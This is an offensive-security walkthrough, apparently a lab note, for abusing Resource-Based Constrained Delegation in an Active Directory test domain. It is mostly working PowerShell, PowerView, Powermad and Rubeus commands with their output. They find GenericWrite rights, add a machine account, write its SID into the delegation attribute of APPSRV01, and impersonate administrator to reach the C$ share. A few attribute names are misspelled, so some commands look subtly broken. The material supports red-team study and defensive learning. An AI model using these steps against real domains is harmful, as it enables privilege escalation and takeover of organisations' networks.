# Resource-Based Constrained Delegation

* RBCD - Resource Based Constrained Delegation
  * **msDS-AllowedToActOnBehalfOfOtherIdentity**
  * Configured on backend service
    * The SID of the frontend service is written to the backend service
    * Frontend service must have SPN
* Any attack against RBCD needs to happen from computer account or service account with SPN

## Attack Flow

Starts by compromising a domain account that has GenericWrite access right on a computer account object

### Enumeration

```bash
# Enumerate to find out that the hacked account 
# has GenericWrite access to which account

PS C:\> Get-DomainComputer | Get-ObjectAcl -ResolveGUIDs | Foreach-Object {$_ | Add-Member -NotePropertyName Identity -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier.value) -Force; $_} | Foreach-Object {if ($_.Identity -eq $("$env:UserDomain\$env:Username")) {$_}}
...
ObjectDN                : CN=APPSRV01,OU=Computers,DC=xdrlab,DC=local
ActiveDirectoryRights   : ListChildren, ReadProperty, GenericWrite
...
Identity                : XDRLAB\jieliau
# Above shows XDRLAB\jieliau has the GenericWrite access to APPSRV01
# Means XDRLAB\jieliau can add SID to msDS-AllowedToActOnBehalfOfOtherIdentity
```

### Add Computer Account

```bash
# By default, authenticated user can create up to 10 computer account
# To check your computer account creation quota

PS C:\> Get-DomainObject -Identity XDRLAB -Properties ms-DS-MachineAccountQuota

# Create new computer account

PS C:\> . .\Powermad.ps1
PS C:\> New-MachineAccount -MachineAccount myComputer -Password $(ConvertTo-SecureString 'password' -AsPlainText -Force)
# To check myComputer is created or not
PS C:\> Get-Domaincomputer -Identity mycomputer
```

### Add the SID to Backend Service

```bash
PS C:\> $sid =Get-DomainComputer -Identity myComputer -Properties objectsid | Select -Expand objectsid
PS C:\> $SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$($sid))"

PS C:\> $SDbytes = New-Object byte[] ($SD.BinaryLength)
PS C:\> $SD.GetBinaryForm($SDbytes,0)
PS C:\> Get-DomainComputer -Identity APPSRV01 | Set-DomainObject -Set @{'msds- allowedtoactonbehalfofotheridentity'=$SDBytes}
```

### Check msDS-AllowedToActOnBehalfForOtherIdentity

```bash
PS C:\> $RBCDbytes = Get-DomainComputer APPSRV01 -Properties 'msds-allowedtoactonbehalforotheridentity' | select -expand msds-allowedtoactonbehalforotheridentity
PS C:\> $Descriptor = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $RBCDbytes, 0
PS C:\> $Descriptor.DiscretionaryAcl
```

### Attack

```bash
PS C:\> .\Rubeus.exe hash /password:password
...
[*] rc4_hmac : 2892D26CDF84D7A70E2EB3B9F05C425E

PS C:\> .\Rubeus.exe s4u /user:myComputer$ /rc4:2892D26CDF84D7A70E2EB3B9F05C425E /impersonateuser:administrator /msdsspn:CIFS/appsrv01.xdrlab.local /ptt
```

### Check

```bash
# Use klist to check the TGS ticket
PS C:\> klist
#0> Client: administrator @ XDRLAB.LOCAL
    Server: CIFS/XDRLAB.LOCAL @ XDRLAB.LOCAL
    
PS C:\> dir \\APPSRV01\C$
```
